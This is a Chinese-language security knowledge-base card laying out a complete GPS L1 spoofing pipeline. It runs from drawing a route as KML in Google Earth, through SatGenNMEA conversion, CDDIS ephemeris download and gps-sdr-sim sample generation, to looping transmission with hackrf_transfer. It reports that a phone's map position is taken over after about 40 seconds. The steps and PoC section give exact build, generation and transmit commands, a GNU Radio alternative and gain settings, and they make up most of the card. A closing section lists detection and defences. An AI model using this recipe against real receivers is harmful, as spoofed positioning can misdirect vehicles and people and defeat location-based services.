---
id: iot-vehicle-gps-l1-spoofing-kml-satgen-nmea-brdc-cddis-pipeline
title: GPS L1 欺骗实操链路：Google Earth KML 画轨迹 → SatGenNMEA 转 NMEA/ECEF → gps-sdr-sim 配 CDDIS 当天 brdc 星历 → HackRF -R 发射并等约 40s 接管定位
type: scenario
domain: iot
path: iot/vehicle
technique: gps-l1-spoofing-kml-satgen-nmea-brdc-pipeline
tags:
- iot
- vehicle
- gps
- gnss
- spoofing
- sdr
- hackrf
- gps-sdr-sim
- satgen
- nmea
- ecef
- kml
- brdc
- cddis
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1284
  verified_at: '2026-12-15T03:23:28+08:00'
  notes: 已对照原文与 23 张图核对：KML/SatGenNMEA/CDDIS brdc 选取/gps-sdr-sim -g/-u/-l/hackrf_transfer -R/40s 接管/GNU Radio 流图均一致；与基础卡 iot-vehicle-gps-l1-spoofing-gps-sdr-sim-hackrf 为同场景变体（dedup related），新增实操细节不同链；原文静态坐标 91.106.674842 疑为笔误；未实机复现。
url: /docs/iot/vehicle/iot-vehicle-gps-l1-spoofing-kml-satgen-nmea-brdc-cddis-pipeline/
draft: false
kb_aliases:
- GPS 欺骗 轨迹制作
- SatGenNMEA KML 转 NMEA
- gps-sdr-sim -g NMEA -u ECEF
- CDDIS brdc 星历下载
- hackrf_transfer -R GPS
- KML 轨迹 转 ECEF
---

## 一句话结论

在 GPS L1 欺骗的已有工具链之上，本文补全了“轨迹与星历从哪来”的实操链路：Google Earth 画出 KML 路径（只含关键坐标点，不含加减速），用 LabSat 的免费小工具 SatGenNMEA（Google Earth Import）转成 NMEA 或 ECEF CSV 轨迹；从 NASA CDDIS 的 `ftp://cddis.gsfc.nasa.gov/pub/gps/data/daily/<年>/brdc/` 下载当天广播星历（取 `19n.Z` 文件，最新一组偏小/不完整时取倒数第二组）；`gps-sdr-sim -e <brdc> -g <NMEA轨迹> -b 8`（或 `-u <ECEF轨迹>`，静态用 `-l 纬度,经度,海拔`）生成 `gpssim.bin`；`hackrf_transfer -t gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 47 -R` 重复发射，等待约 40 秒后手机定位被拉入伪造轨迹。

## 原理

- **接收机“认强信号”**：GPS 接收设备会去锁定信号最强/最稳定的信号源——这是欺骗能成立的前提（与已有基础卡相同）。
- **KML 只有几何，没有运动学**：Google Earth 保存的 KML 路径只是关键坐标点的连点，没有加速/减速/静止等时间-速度剖面；gps-sdr-sim 需要的是带时间戳的 NMEA 或 ECEF（CSV：`时间(秒), x, y, z`，如 `0.0,-3813477.954, 3554276.552, 3662785.237`）轨迹，因此必须用 SatGenNMEA（LabSat SatGen 的免费极简版，Google Earth Import 标签页选 KML→输出 trace 文件，可生成 NMEA 语句如 `$GPGGA,090000.00,3008.2613682,N,12016.9988461,E,1,05,2.87,160.00,M,-21.3213,M,*72` 或 ECEF）把 KML 转成物理上连贯的运动轨迹。
- **星历（导航电文）要当天**：gps-sdr-sim 需要 RINEX 广播星历（brdc 文件）。NASA CDDIS 的 `ftp://cddis.gsfc.nasa.gov/pub/gps/data/daily/<年>/brdc/` 每天回传 `brdcDDD0.19n.Z`（如 `brdc1760.19n.Z`）；最新一天刚回传的文件体量偏小/不完整，就选倒数第二组较完整的数据，只下载 `19n.Z` 结尾的文件，解压（`brdc1760.19n`）。旧星历欺骗成功率很低。
- **gps-sdr-sim 两种轨迹参数**：NMEA 轨迹用 `-g <轨迹文件>`；ECEF 轨迹用 `-u <轨迹文件>`；静态坐标用 `-l <纬度>,<经度>,<海拔>`；`-e <导航电文>` 必填；`-b 8` 为 8-bit 采样（HackRF 用 8，bladeRF 用 16）；输出默认 `gpssim.bin`（`-o` 可改）。
- **发射**：`hackrf_transfer -t gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 47 -R`（`-f` 1575.42MHz L1，`-s` 2.6Msps 采样率，`-a 1` 开增益，`-x` 增益 0~47，`-R` 重复发送同一文件循环发射）。
- **为什么等 40 秒**：接收端需要连续接收足够长时间、足够强且稳定的伪造信号后，才会把定位源从真实卫星切到伪造信号；作者实测 5 秒时坐标未变，约 40s 后百度地图定位进入伪造轨迹并随轨迹移动。
- **异常必须重启 HackRF**：每次脚本非正常结束后，要重启 HackRF One 让其回到正常初始化状态，否则下一次发射可能无效。
- **替代发射**：也可以用 GNU Radio 流图：File Source（gpssim.bin，Repeat=Yes）→ IChar To Complex → osmocom Sink（device args `hackrf`，samp_rate 2.6M，Frequency 1.57542e9，RF gain 10、IF gain 20、BB gain 20）。

## 触发条件

- HackRF One（或 BladeRF）+ 1575.42MHz 天线 + 带 USB 直通的虚拟机（如 VMware 共享文件夹传 KML/brdc 文件）。
- 当天可下载的 CDDIS brdc 星历（`19n.Z`）与目标附近的合法授权测试场景。
- 目标手机/导航设备使用民用 GPS L1、在发射距离内、未做信号认证/融合校验。
- 等待约 40 秒的接管窗口；中途脚本异常需重启 HackRF。

## 利用步骤

1. Google Earth → 在目标区域用“添加路径”勾出轨迹（如凯旋门周边），右键“将位置另存为” → `test.kml`，放入虚拟机共享目录。
2. SatGenNMEA → Google Earth Import 选 `test.kml` → 输出 NMEA（`-g` 用）或 ECEF CSV（`-u` 用）轨迹文件（如 `text.txt` / `triuvphv3.txt`）。
3. 打开 CDDIS `brdc` 目录（`ftp://cddis.gsfc.nasa.gov/pub/gps/data/daily/2019/brdc/`），下载较完整的 `brdcDDD0.19n.Z`（如 `brdc1760.19n.Z`），解压出 `brdc1760.19n` 放到共享目录/虚拟机。
4. 编译 gps-sdr-sim：`git clone https://github.com/osqzss/gps-sdr-sim.git; cd gps-sdr-sim; gcc gpssim.c -lm -O3 -o gps-sdr-sim`。
5. 生成采样：轨迹 `./gps-sdr-sim -e brdc1760.19n -g <NMEA轨迹> -b 8`（或 `-u <ECEF轨迹>`）；静态 `./gps-sdr-sim -e brdc1760.19n -l 26.616147,91.106.674842,100 -b 8`。
6. 发射：`hackrf_transfer -t gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 47 -R`，保持约 40 秒；观察目标机百度地图定位是否落入伪造轨迹并运动。
7. 若脚本异常退出，重启 HackRF 后重试。

## PoC

```bash
# 编译
git clone https://github.com/osqzss/gps-sdr-sim.git && cd gps-sdr-sim
gcc gpssim.c -lm -O3 -o gps-sdr-sim

# 动态轨迹：NMEA（-g）或 ECEF（-u），均需当天 brdc 星历
./gps-sdr-sim -e brdc1760.19n -g trace_nmea.txt -b 8
./gps-sdr-sim -e brdc1760.19n -u trace_ecef.csv -b 8

# 静态坐标
./gps-sdr-sim -e brdc1760.19n -l 26.616147,91.106674842,100 -b 8

# HackRF 循环发射 L1
hackrf_transfer -t gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 47 -R
```

（ECEF CSV 形如：`0.0,-3813477.954, 3554276.552, 3662785.237`；NMEA 行形如 `$GPGGA,090000.00,3008.2613682,N,12016.9988461,E,1,05,2.87,...`）

## 变体与关联

- 基础场景卡（原理、静态/动态与检测防御）：[[iot-vehicle-gps-l1-spoofing-gps-sdr-sim-hackrf]]。
- 替代发射：GNU Radio 流图（File Source → IChar To Complex → osmocom Sink hackrf）；或 PortaPack GPS Simulator。
- 关联：[[defense-detection-gnss-rawx-common-mode-pseudorange-step]]（GNSS 欺骗检测）。
- 边界：星历过期、接收端 40s 内未锁定伪造信号、未重启 HackRF、或目标启用 GNSS+INS 融合/信号认证时失败。

## 检测与防御

- 检测：真机观测定位突变/沿轨迹运动但 IMU/车速不符；卫星数/信号强度异常；星历时间与真实时间不符。
- 防御：GNSS+INS 融合、地图匹配、多星座/多频；信号认证（OSNMA）；对基于定位的业务做二次校验。
